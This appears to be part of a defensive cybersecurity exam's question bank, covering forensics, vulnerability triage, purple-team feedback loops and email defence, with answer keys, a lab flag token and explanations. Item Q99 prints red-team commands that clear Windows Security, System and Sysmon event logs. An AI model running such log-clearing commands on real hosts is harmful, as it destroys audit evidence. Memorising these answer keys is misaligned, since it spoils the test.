        "Memory → network connections and routing state → running processes and open handles → disk image → backups and archives",
        "Backups and archives → disk image → configuration → memory → network state",
        "Memory → disk image → network state → process list, interleaved as the analyst prefers",
      ],
      answer: { type: "mcq", idx: 1, explain: "Order of volatility: RAM and CPU registers die first, then live network state (connections, ARP, listeners), then process state, then disk, then archival media — you collect most-volatile first because every later action (even running your own tools) overwrites the earlier classes. Anything that images disk before memory, or starts from backups, is destroying the most perishable evidence before capturing it." },
    },
    // ---- Q91 Log4Shell remediation ----
    {
      idx: 91,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "During the Log4Shell (CVE-2021-44228) response, a team cannot upgrade log4j-core 2.14.1 immediately and proposes setting -Dlog4j2.formatMsgNoLookups=true fleet-wide as 'the fix'. Which guidance is technically accurate?",
      options: [
        "The JVM property fully remediates CVE-2021-44228 in all configurations",
        "The property is a stopgap with documented bypass cases (not all lookup paths honor it), so the priority is upgrading log4j-core to 2.17+ (also covering CVE-2021-45046/CVE-2021-45105), with removing the JndiLookup class only as an emergency fallback",
        "Only log4j 1.x is affected, so the fleet on 2.14.1 needs no action",
        "Upgrading the JDK to the latest patch level remediates the vulnerability without touching log4j",
      ],
      answer: { type: "mcq", idx: 1, explain: "formatMsgNoLookups blocks lookups in the most common message-pattern path but was demonstrably insufficient for other lookup contexts, and the follow-on CVEs (45046, 45105) fixed additional denial-of-service and bypass issues through 2.17. The real remediation is the library upgrade; the property and JndiLookup removal are bridges for the hours in between. Log4j 1.x was not the vulnerable line, and no JDK patch addresses the library's JNDI lookup behavior." },
    },
    // ---- Q92 deception validation ----
    {
      idx: 92,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "A purple exercise includes triggering a decoy file share (canary) and honey credentials planted during the previous quarter. What does this validate within the feedback loop?",
      options: [
        "The encryption strength of the decoy data",
        "That deception telemetry actually reaches the SOC and drives a response within target time — measuring the detection path end-to-end, from canary trip to analyst action",
        "That decoys can replace detection rules for the covered assets",
        "The red team's ability to avoid decoys",
      ],
      answer: { type: "mcq", idx: 1, explain: "A canary nobody alerts on is decoration — the exercise validates the full path: trip, telemetry, alerting, routing, and a human (or automation) responding within the target time. Decoys complement detections rather than replace them (they cover the blind spots), and while red teams do try to avoid decoys, that is the adversary-side variable, not the control being validated." },
    },
    // ---- Q93 LSASS protected process ----
    {
      idx: 93,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "An attacker's credential dumper fails on every endpoint with: 'ERROR_ACCESS_DENIED (0x0000005) opening handle to lsass.exe — target is a protected process'. Which control produced this failure?",
      options: [
        "LSASS is running as a protected process (RunAsPPL), so only trusted, signed processes can obtain handles to it",
        "LSASS is running with SMB signing enabled",
        "The tool requires a domain admin context to open LSASS handles",
        "Credential Guard virtualizes LSASS entirely, making handles impossible for any process",
      ],
      answer: { type: "mcq", idx: 0, explain: "RunAsPPL launches LSASS as a Protected Process Light: the kernel refuses handle access (the 0x5 the tool hit) to processes that are not signed/trusted — killing commodity dumpers like the one described. Credential Guard is a different control (secrets are isolated into VBS, and it does not make handles impossible), SMB signing is a network-integrity feature, and no admin context bypasses PPL handle policy." },
    },
    // ---- Q94 gap report artifact ----
    {
      idx: 94,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "A purple exercise closed with 11 detections verified and 3 techniques missed. Which artifact best carries those results into engineering work after the debrief?",
      options: [
        "A slide deck with attack screenshots for the executive readout",
        "A detection-gap report mapped to ATT&CK technique and data-source requirements, with an owner and due date per gap, each linked to a tracking ticket",
        "An email thread between the red and blue leads summarizing what happened",
        "The raw test logs archived to cold storage with the exercise name",
      ],
      answer: { type: "mcq", idx: 1, explain: "The gap report is the machine-readable contract between the exercise and the backlog: technique, why it was missed (logic vs telemetry vs routing), what data source is required, who owns it, and when it is due — each gap traceable to a ticket that can be re-verified in the next exercise. Decks inform, threads decay, and cold-storage logs are only evidence, not work items." },
    },
    // ---- Q95 PRACTICAL vulnerability triage ----
    {
      idx: 95,
      type: "practical",
      domain: "Vulnerability Management",
      points: 30,
      prompt: "PRACTICAL LAB — week 46 scan triage: pick tonight's emergency patch.",
      practical: {
        brief:
          "Week 46 vulnerability triage is due: 214 findings, one emergency change window tonight, and a change board that wants a single defensible choice. You are the vulnerability manager working from vm-ws-01. The scanner farm holds the export and the priority tickets.",
        task:
          "Pull the week 46 export from the scan farm, decide which asset gets tonight's emergency patch, and recover the priority token from the ticket.",
        format: "rtd{snake_case_words}",
        env: {
          host: "vm-ws-01",
          user: "vmngr",
          os: "Ubuntu 22.04",
          motd: "Vulnerability management console — weekly triage (week 46)",
          files: {
            "/home/vmngr/triage/sop-triage.md": `WEEKLY VM TRIAGE SOP
1. Pull the scanner export from the farm:  ssh scan@scan-farm-01
   (summary tool on the farm:  vulnreport week46)
2. Cross-reference findings against the KEV watchlist and the EPSS table.
3. Open the PRIORITY ticket for the asset combining KEV listing, internet
   exposure and highest EPSS — tickets live on the farm (/home/scan/tickets/).
`,
            "/home/vmngr/triage/kev-watchlist.txt": `CISA KEV entries relevant to our inventory (excerpt, 2024-11-14):
CVE-2021-44228   (log4shell)      — listed
CVE-2021-34527   (printnightmare) — listed
CVE-2017-0144    (eternalblue)    — listed
(not listed: CVE-2019-11043 php-fpm)
`,
            "/home/vmngr/triage/epss-scores.csv": `cve,epss_30d_probability,epss_percentile
CVE-2021-44228,0.94,0.99
CVE-2021-34527,0.31,0.97
CVE-2017-0144,0.02,0.95
CVE-2019-11043,0.01,0.77
`,
            "/home/vmngr/triage/assets.csv": `asset,os,exposure,owner
dmz-pay-01,Linux,Internet-facing,payments
int-dc-02,Windows Server,Internal,idm
legacy-otp-01,Windows 2008,Internal,ot-ops
dmz-static-04,Linux,Internet-facing,webops
`,
            "/home/vmngr/triage/notes-week46.txt": `Week 46 triage: 214 findings, 12 unique CVEs.
Hot candidates: dmz-pay-01 (java stack), int-dc-02 (print spooler),
legacy-otp-01 (SMBv1), dmz-static-04 (php).
Pick ONE asset for the emergency change tonight; the ticket states the rationale.
`,
          },
          systems: [
            {
              host: "scan-farm-01",
              user: "scan",
              os: "Ubuntu 22.04",
              motd: "scan-farm-01 — scanner export host",
              files: {
                "/home/scan/exports/README.txt": `Weekly exports land here as weekNN-scan.txt.
Summary tool:  vulnreport <week>
Priority tickets: /home/scan/tickets/ (one emergency ticket per week).
`,
                "/home/scan/exports/week46-scan.txt": `# scan-farm-01 export — week 46 — 214 findings
dmz-pay-01;CVE-2021-44228;log4j-core 2.14.1 embedded in payments-api;cvss 10.0
int-dc-02;CVE-2021-34527;print spooler service enabled;cvss 8.8
legacy-otp-01;CVE-2017-0144;SMBv1 enabled (OT requirement);cvss 8.1
dmz-static-04;CVE-2019-11043;php-fpm behind nginx;cvss 9.8
... (210 low/medium findings: TLS versions, banners, headers)
`,
                "/home/scan/tickets/PRIORITY-4620.md": `PRIORITY TICKET 4620 — week 46 emergency change
Asset: dmz-pay-01 — CVE-2021-44228 (Log4Shell).
Rationale: the only asset combining KEV listing, internet exposure and
near-ceiling EPSS (0.94); CVSS 10.0 secondary. int-dc-02 is internal with the
print service unused; legacy-otp-01 is isolated with low EPSS; dmz-static-04
is not KEV-listed with EPSS 0.01.
Action: upgrade log4j-core to a fixed release tonight (CHG-9013).
Priority token for the platform record: rtd{patch_priority_locked}
`,
              },
              commands: {
                "vulnreport week46": `VULNREPORT week46 (scan-farm-01) — top findings by asset
asset          cve             cvss   epss   kev   exposure
dmz-pay-01     CVE-2021-44228  10.0   0.94   YES   Internet-facing (payments API)
int-dc-02      CVE-2021-34527   8.8   0.31   YES   Internal (print spooler)
legacy-otp-01  CVE-2017-0144    8.1   0.02   YES   Internal (OT segment)
dmz-static-04  CVE-2019-11043   9.8   0.01   no    Internet-facing (php-fpm)
(210 lower-severity findings omitted)
`,
              },
            },
          ],
        },
      },
      answer: { type: "input", accepted: ["rtd{patch_priority_locked}"], explain: "Cross-referencing the export with the KEV watchlist, EPSS table and asset exposures: dmz-pay-01 is the only asset that combines a KEV-listed CVE (Log4Shell), near-ceiling EPSS (0.94), internet exposure and a critical business function. The week's priority ticket on the scan farm documents the choice and carries the priority token." },
    },
    // ---- Q96 retro practice ----
    {
      idx: 96,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "After each purple exercise, which practice actually closes the feedback loop between red and blue?",
      options: [
        "The red team delivers its report and the blue team acknowledges receipt",
        "A joint red/blue retrospective that produces tracked detection-improvement tickets with owners and due dates, whose completion is verified before the next exercise re-tests them",
        "A weekly status meeting where both leads report progress verbally",
        "Escalating every missed detection to the CISO for a reprimand",
      ],
      answer: { type: "mcq", idx: 1, explain: "The loop closes only when findings become tracked work that is verified: joint retros surface root causes (logic, telemetry, routing), tickets make the improvements owned and dated, and the next exercise re-executes the same techniques to prove the fix. Acknowledged reports and verbal updates produce no work items, and fear-based escalation teaches teams to hide misses." },
    },
    // ---- Q97 lateral movement evidence multi ----
    {
      idx: 97,
      type: "multi",
      domain: "Network Defense",
      points: 10,
      prompt:
        "You are building an east-west lateral-movement detection strategy and selecting telemetry sources. Which THREE of these genuinely evidence lateral movement via remote shares and remote logons?",
      options: [
        "Perimeter firewall egress-deny logs",
        "Windows Security event 5145 — network share object accessed (with the share path and source workstation)",
        "Certificate transparency logs for TLS certificates",
        "Zeek SMB/CIFS file-transfer session logs (file names, source and destination)",
        "Windows Security 4624 logons with Logon Type 3 from unusual source hosts",
      ],
      answer: { type: "multi", idxs: [1, 3, 4], explain: "Share access (5145), SMB file activity (Zeek smb_files), and remote interactive-less logons (type-3 4624 with anomalous source pairing) are the canonical lateral-movement trio — each adds a different pivot angle (object, file, session). Egress firewall denies describe north-south blocking at the perimeter, and certificate transparency is an external TLS-issuance telemetry, neither of which sees east-west remote-share activity." },
    },
    // ---- Q98 audit log gap ----
    {
      idx: 98,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "Event 1102 (audit log cleared) fires at 02:14 on a server, and the analyst needs to bound what the cleared window contained. Which independent technique brackets the deleted range?",
      options: [
        "Compare the log's EventRecordID sequence across the clear event and the oldest surviving entry's timestamp — record IDs are monotonically increasing, so the discontinuity plus timestamps bounds the gap",
        "Reboot the server to restore the cleared events from the registry cache",
        "Check the Recycle Bin for .evtx files",
        "The gap is unrecoverable by definition once the log is cleared",
      ],
      answer: { type: "mcq", idx: 0, explain: "EventRecordIDs increase monotonically per channel: the last record before the 1102 and the first after it reveal how many records the deleted window held, and adjacent timestamps (the channel's own events, plus 5145/4624-style sources on other hosts referencing the same box) bracket its duration. Windows does not cache cleared events across reboots, .evtx deletion is not a Recycle Bin operation, and 'unrecoverable' confuses the deleted content with the provable existence and size of the gap." },
    },
    // ---- Q99 scenario: wevtutil technique ----
    {
      idx: 99,
      type: "scenario",
      domain: "Purple Feedback Loops",
      points: 20,
      prompt: "HANDS-ON — identify the anti-forensics technique from the purple run artifacts.",
      scenario: {
        brief:
          "During a purple exercise the red operator executed an anti-forensics action on a target host, and the initial detection review wants it mapped to ATT&CK for the gap analysis. The artifacts below show what was executed and what the SIEM saw.",
        artifacts: [
          {
            name: "red operator log (RUN-121 excerpt)",
            body: `14:02:31  target: srv-file-01  (operator: red-04)
14:02:31  cmd: wevtutil cl Security
14:02:33  cmd: wevtutil cl System
14:02:35  cmd: wevtutil cl C:\\Windows\\System32\\winevt\\Logs\\Microsoft-Windows-Sysmon%4Operational.evtx
14:02:36  result: all three channels report "cleared" (exit 0)`,
          },
          {
            name: "SIEM search result (post-run review)",
            body: `search: host=srv-file-01 (Security channel) 02:00-15:00
events found: 0  (expected: several hundred from routine auth activity)
correlation: last forwarded Security event 13:58:02, none after
detection status for the clearing action: NOT DETECTED (no 1102 alert routed)`,
          },
        ],
        task:
          "Submit the ATT&CK sub-technique ID for the anti-forensics action executed at 14:02 (clearing Windows event logs).",
        format: "The sub-technique ID, e.g. T1234.001.",
      },
      answer: { type: "input", accepted: ["T1070.001", "T1070.1"], explain: "wevtutil cl <channel> empties Windows event logs — ATT&CK Indicator Removal: Clear Windows Event Logs, sub-technique T1070.001 under Defense Evasion. The SIEM artifact corroborates it (zero events after 13:58 despite routine activity), and the exercise's finding is the unrouted 1102 alert — the classic detection gap for this technique." },
    },
    // ---- Q100 lookalike domain defense ----
    {
      idx: 100,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "A BEC wave arrives from ce0.nordwind-logistics.example (zero for 'o') and Cyrillic-homoglyph variants of your executive domains. Which detection approach is most effective?",
      options: [
        "Blocking all external email during the campaign window",
        "Inbound mail rules that flag lookalike and homoglyph domains and unregistered-sender domains, combined with display-name matching of executives, plus ongoing monitoring of new registrations that imitate the corporate domain (DNSTwist-style)",
        "Raising the spam score for every message with attachments",
        "Relying on DKIM-only filtering, since lookalike domains never sign properly",
      ],
      answer: { type: "mcq", idx: 1, explain: "Lookalike detection is a fuzzy-matching problem: rules that score visual/phonetic similarity and homoglyphs against your domains, correlated with executive display names, catch the impersonation at delivery — while registration monitoring gives early warning of the next campaign's infrastructure. Blanket external blocking and attachment scoring blunt entire business functions without targeting the pattern, and DKIM filtering is irrelevant because the attacker's lookalike domain legitimately passes DKIM for itself." },
    },
  ],
};
